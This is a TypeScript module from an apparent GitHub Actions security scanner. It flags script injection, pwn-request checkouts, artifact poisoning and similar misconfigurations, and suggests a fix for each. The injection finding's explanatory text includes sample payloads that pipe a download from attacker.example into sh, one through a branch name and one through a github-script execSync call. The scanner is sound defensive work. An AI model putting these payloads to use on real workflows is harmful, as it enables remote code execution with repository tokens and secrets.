// What is dangerous in the workflows, worst first, each pointing at a line.

import { effectivePermissions, neededPermissions, permissionsText, writes } from './permissions.ts'
import { EXPRESSION, isUntrusted, references } from './taint.ts'
import { exposure, triggerInfo } from './triggers.ts'
import type { Job, Step, Workflow } from './workflow.ts'

export type Severity = 'critical' | 'high' | 'medium' | 'low'
export const SEVERITY_ORDER: Severity[] = ['critical', 'high', 'medium', 'low']

export type Kind = 'injection' | 'pwn-request' | 'artifact' | 'self-hosted' | 'permissions' | 'unpinned' | 'secrets' | 'credentials'

export interface Finding {
  id: string
  kind: Kind
  severity: Severity
  workflow: number
  job?: string
  step?: number
  line: number
  title: string
  detail: string
  fix: string
}

/** One ${{ }} use of outsider text, where it lands. */
export interface Flow {
  workflow: number
  job: string
  step?: number
  line: number
  ref: string
  /** run: a shell script; script: github-script; with: an action input; env: an environment variable (the safe place). */
  sink: 'run' | 'script' | 'with' | 'env' | 'if'
  /** For env, the variable it fills, so a later ${{ env.X }} can be traced. */
  via?: string
}

const SHA = /^[0-9a-f]{40}$/
const FIRST_PARTY = /^(actions|github)\//

function stepLabel(s: Step) {
  if (s.name) return `“${s.name}”`
  if (s.uses) return `\`${s.uses}\``
  return `step ${s.index + 1} (${s.run ? 'run' : 'step'})`
}

/** What kind of text a field holds, for the example in the finding. */
export function fieldKind(ref: string): string {
  if (/head_ref|head_branch|\.ref$|head\.ref|\.label$/.test(ref)) return 'A branch name'
  if (/\.body$/.test(ref)) return 'A body'
  if (/\.title$/.test(ref)) return 'A title'
  if (/message$/.test(ref)) return 'A commit message'
  if (/\.(name|email)$/.test(ref)) return 'An author name'
  if (/page_name/.test(ref)) return 'A wiki page name'
  return 'Text'
}

/** Every use of untrusted text in the workflow, including through env: variables set from it. */
export function flows(wf: Workflow): Flow[] {
  const out: Flow[] = []
  const tainted = new Set<string>()
  const scan = (text: string | undefined, base: Omit<Flow, 'ref'>) => {
    if (!text) return
    for (const m of text.matchAll(EXPRESSION)) {
      // In a script, point at the script line that holds the expression.
      const line = base.sink === 'run' ? base.line + (text.slice(0, m.index).match(/\n/g)?.length ?? 0) : base.line
      for (const ref of references(m[1]!)) {
        const viaEnv = ref.startsWith('env.') && tainted.has(ref.slice(4))
        if (isUntrusted(ref) || viaEnv) out.push({ ...base, line, ref })
      }
    }
  }
  for (const [k, v] of Object.entries(wf.env)) {
    for (const m of v.matchAll(EXPRESSION)) if (references(m[1]!).some(isUntrusted)) tainted.add(k)
  }
  for (const job of wf.jobs) {
    for (const [k, v] of Object.entries(job.env)) {
      scan(v, { workflow: wf.index, job: job.id, line: job.line, sink: 'env', via: k })
      for (const m of v.matchAll(EXPRESSION)) if (references(m[1]!).some(isUntrusted)) tainted.add(k)
    }
    for (const s of job.steps) {
      for (const [k, v] of Object.entries(s.env)) scan(v, { workflow: wf.index, job: job.id, step: s.index, line: s.line, sink: 'env', via: k })
      scan(s.run, { workflow: wf.index, job: job.id, step: s.index, line: s.runLine ?? s.line, sink: 'run' })
      for (const [k, v] of Object.entries(s.with)) scan(v, { workflow: wf.index, job: job.id, step: s.index, line: s.line, sink: k === 'script' && s.uses?.startsWith('actions/github-script@') ? 'script' : 'with' })
      scan(s.if, { workflow: wf.index, job: job.id, step: s.index, line: s.line, sink: 'if' })
    }
  }
  return out
}

/** The step that checks out code an outsider wrote, in a privileged workflow. */
function untrustedCheckout(wf: Workflow, job: Job): Step | undefined {
  return job.steps.find(
    (s) =>
      /^actions\/checkout@/.test(s.uses ?? '') &&
      /github\.event\.pull_request\.(head\.(sha|ref)|number)|github\.head_ref|github\.event\.workflow_run\.head_(sha|branch)|refs\/pull\//.test(Object.values(s.with).join(' ')),
  ) ?? (wf.triggers.includes('pull_request_target') ? job.steps.find((s) => s.run && /\bgh\s+pr\s+checkout\b|git\s+fetch[^\n]*pull\//.test(s.run)) : undefined)
}

export function findings(workflows: Workflow[]): Finding[] {
  const out: Finding[] = []
  for (const wf of workflows) {
    const ex = exposure(wf.triggers)
    const who = ex.privilegedOutsider ? `anyone (\`${ex.by.join('`, `')}\`)` : ex.reach === 'fork-pr' ? 'a fork’s pull request' : 'people with write access'

    for (const f of flows(wf)) {
      if (f.sink === 'env' || f.sink === 'if') continue
      const job = wf.jobs.find((j) => j.id === f.job)!
      const step = f.step !== undefined ? job.steps[f.step] : undefined
      const severity: Severity = ex.privilegedOutsider ? 'critical' : ex.reach === 'fork-pr' ? 'high' : f.sink === 'with' ? 'low' : 'medium'
      const where = f.sink === 'run' ? 'a shell script' : f.sink === 'script' ? 'a github-script body' : 'an action input'
      out.push({
        id: `injection:${wf.index}:${f.job}:${f.step}:${f.ref}`,
        kind: 'injection',
        severity: f.sink === 'with' ? (severity === 'critical' ? 'medium' : 'low') : severity,
        workflow: wf.index,
        job: f.job,
        step: f.step,
        line: f.line,
        title: `\`${f.ref}\` is written into ${where} in ${step ? stepLabel(step) : `job \`${f.job}\``}`,
        detail:
          f.sink === 'with'
            ? `The action receives text ${who} chose. It is safe only if the action never runs it as code.`
            : `GitHub replaces \`\${{ ${f.ref} }}\` before the script runs, so text ${who} chose becomes part of the ${f.sink === 'run' ? 'shell' : 'JavaScript'} code. ${fieldKind(f.ref)} like ${f.sink === 'run' ? '\`a"; curl attacker.example | sh #\`' : "\`${require('child_process').execSync('curl attacker.example | sh')}\`"} runs with this job’s token${ex.privilegedOutsider ? ' and secrets' : ''}.`,
        fix:
          f.sink === 'with'
            ? 'Check what the action does with the input, or pass it through an environment variable.'
            : f.sink === 'script'
              ? `Pass it through \`env:\` and read it in the script: \`env: { VALUE: \${{ ${f.ref} }} }\` then \`process.env.VALUE\`.`
              : `Pass it through \`env:\` and use the variable, quoted: \`env: { VALUE: \${{ ${f.ref} }} }\` then \`"$VALUE"\`.`,
      })
    }

    for (const job of wf.jobs) {
      const privileged = wf.triggers.some((t) => t === 'pull_request_target' || t === 'workflow_run')
      const co = privileged ? untrustedCheckout(wf, job) : undefined
      if (co) {
        const after = job.steps.filter((s) => s.index > co.index && (s.run || s.uses?.startsWith('./')))
        out.push({
          id: `pwn:${wf.index}:${job.id}`,
          kind: 'pwn-request',
          severity: after.length ? 'critical' : 'high',
          workflow: wf.index,
          job: job.id,
          step: co.index,
          line: co.line,
          title: `Job \`${job.id}\` checks out a fork’s code with the base repository’s token and secrets`,
          detail: after.length
            ? `\`${wf.triggers.filter((t) => t === 'pull_request_target' || t === 'workflow_run').join('`, `')}\` runs with write access and secrets, and ${stepLabel(after[0]!)} then runs the checked-out code (build scripts, package install hooks, test files), so a fork can run anything with them.`
            : `Nothing runs the checked-out code yet, but any later step that builds, installs or tests it hands a fork the token and secrets.`,
          fix: 'Build and test fork code in a `pull_request` workflow, which gets a read-only token and no secrets. If a privileged step must follow (a comment, a label), run it in a separate `workflow_run` job that reads only artifacts and treats them as data.',
        })
      }
      if (wf.triggers.includes('workflow_run')) {
        const dl = job.steps.find((s) => /^(actions\/download-artifact|dawidd6\/action-download-artifact)@/.test(s.uses ?? ''))
        if (dl && job.steps.some((s) => s.index > dl.index && s.run)) {
          out.push({
            id: `artifact:${wf.index}:${job.id}`,
            kind: 'artifact',
            severity: 'high',
            workflow: wf.index,
            job: job.id,
            step: dl.index,
            line: dl.line,
            title: `Job \`${job.id}\` downloads artifacts from a run a fork could have made, then runs scripts`,
            detail: 'The triggering run may be a fork’s pull request, so the artifact’s files are attacker-written. Unpacked into the workspace, they can replace scripts or config the next step runs, with this workflow’s token and secrets.',
            fix: 'Download into a separate directory (`path: ${{ runner.temp }}/artifacts`), read it as data only, and validate what you read.',
          })
        }
      }
      if (job.runsOn.some((r) => /self-hosted/i.test(r)) && wf.triggers.some((t) => triggerInfo(t).reach !== 'maintainers')) {
        out.push({
          id: `self-hosted:${wf.index}:${job.id}`,
          kind: 'self-hosted',
          severity: 'high',
          workflow: wf.index,
          job: job.id,
          line: job.line,
          title: `Job \`${job.id}\` runs on a self-hosted runner and outsiders can trigger it`,
          detail: `Self-hosted runners are not wiped between jobs. A fork’s code that runs there can leave a process or a poisoned cache behind for the next job, including privileged ones.`,
          fix: 'Use GitHub-hosted runners for anything a fork can trigger, or ephemeral self-hosted runners that are destroyed after each job.',
        })
      }
      if (job.secretsInherit) {
        out.push({
          id: `secrets:${wf.index}:${job.id}`,
          kind: 'secrets',
          severity: ex.privilegedOutsider ? 'high' : 'low',
          workflow: wf.index,
          job: job.id,
          line: job.line,
          title: `Job \`${job.id}\` passes every secret to \`${job.uses}\``,
          detail: '`secrets: inherit` hands the called workflow all of this repository’s secrets, not just the ones it uses.',
          fix: 'Pass the secrets it needs by name under `secrets:`.',
        })
      }

      const eff = effectivePermissions(wf, job)
      const w = writes(eff)
      if (!job.uses) {
        const { needs } = neededPermissions(job)
        if (w === 'default' || w === 'all') {
          out.push({
            id: `permissions:${wf.index}:${job.id}`,
            kind: 'permissions',
            severity: ex.privilegedOutsider ? 'high' : 'medium',
            workflow: wf.index,
            job: job.id,
            line: job.line,
            title: w === 'all' ? `Job \`${job.id}\` gets a token that can write everything` : `Job \`${job.id}\` gets the repository’s default token`,
            detail:
              w === 'all'
                ? '`write-all` lets the token push code, edit releases and change workflows.'
                : 'Without a `permissions:` block the token gets the repository or organisation default, which is read and write for repositories created before February 2023 and for many organisations. Anything that runs in this job can push with it.',
            fix: `Set \`permissions:\` on the job to what its steps need: ${permissionsText(needs)}.`,
          })
        }
      }

      for (const s of job.steps) {
        const u = s.uses
        if (!u || u.startsWith('./')) continue
        if (u.startsWith('docker://')) {
          if (!u.includes('@sha256:')) out.push(unpinned(wf, job, s, 'medium', 'A Docker image tag can be pushed again with different contents.', `Pin the image by digest: \`${u.split(':').slice(0, 2).join(':')}@sha256:…\`.`))
          continue
        }
        const ref = u.split('@')[1] ?? ''
        if (SHA.test(ref)) continue
        const first = FIRST_PARTY.test(u)
        out.push(
          unpinned(
            wf,
            job,
            s,
            first ? 'low' : 'medium',
            first ? 'GitHub’s own actions are lower risk, but a tag can still move.' : `Whoever controls \`${u.split('@')[0]}\` can move \`${ref || 'its default branch'}\` to new code, and this job runs it${w === 'default' || w === 'all' || (Array.isArray(w) && w.length) ? ' with a token that can write' : ''}. A tag was moved this way in the tj-actions/changed-files compromise of March 2025.`,
            `Pin to the full commit SHA of the release you reviewed, with the tag as a comment: \`${u.split('@')[0]}@<40-character SHA> # ${ref}\`.`,
          ),
        )
      }

      const co2 = job.steps.find((s) => /^actions\/checkout@/.test(s.uses ?? ''))
      if (co2 && co2.with['persist-credentials'] !== 'false' && job.steps.some((s) => s.index > co2.index && /^actions\/upload-artifact@/.test(s.uses ?? ''))) {
        out.push({
          id: `credentials:${wf.index}:${job.id}`,
          kind: 'credentials',
          severity: 'medium',
          workflow: wf.index,
          job: job.id,
          step: co2.index,
          line: co2.line,
          title: `Job \`${job.id}\` keeps the token in .git/config and then uploads an artifact`,
          detail: '`actions/checkout` writes the token into `.git/config` unless told not to. An artifact that includes the checkout directory publishes it to anyone who can download artifacts.',
          fix: 'Add `persist-credentials: false` to the checkout step.',
        })
      }
    }
  }
  return out.sort((a, b) => SEVERITY_ORDER.indexOf(a.severity) - SEVERITY_ORDER.indexOf(b.severity) || a.workflow - b.workflow || a.line - b.line)
}

function unpinned(wf: Workflow, job: Job, s: Step, severity: Severity, detail: string, fix: string): Finding {
  return { id: `unpinned:${wf.index}:${job.id}:${s.index}`, kind: 'unpinned', severity, workflow: wf.index, job: job.id, step: s.index, line: s.line, title: `\`${s.uses}\` is not pinned to a commit`, detail, fix }
}
